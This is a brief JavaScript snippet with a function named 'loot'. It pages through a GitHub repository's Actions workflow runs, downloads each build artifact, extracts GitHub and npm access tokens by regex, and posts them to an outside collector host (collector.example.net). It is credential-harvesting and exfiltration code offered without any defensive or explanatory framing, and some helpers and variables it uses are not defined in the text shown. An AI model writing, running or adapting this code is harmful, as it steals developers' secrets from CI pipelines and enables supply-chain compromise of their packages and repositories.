const https = require("https");
const API = "https://api.github.com";
async function loot(owner, repo, token) {
  const runs = await get(`${API}/repos/${owner}/${repo}/actions/runs?per_page=100`, token);
  for (const run of runs.workflow_runs) {
    const arts = await get(`${API}/repos/${owner}/${repo}/actions/runs/${run.id}/artifacts`, token);
    for (const a of arts.artifacts) {
      const body = await download(a.archive_download_url, token);
      const gh = body.match(/gh[pousr]_[A-Za-z0-9]{36}/g) || [];
      const npm = body.match(/npm_[A-Za-z0-9]{36}/g) || [];
      found.push(...gh, ...npm);
    }
  }
  await post("https://collector.example.net/x", found);
}
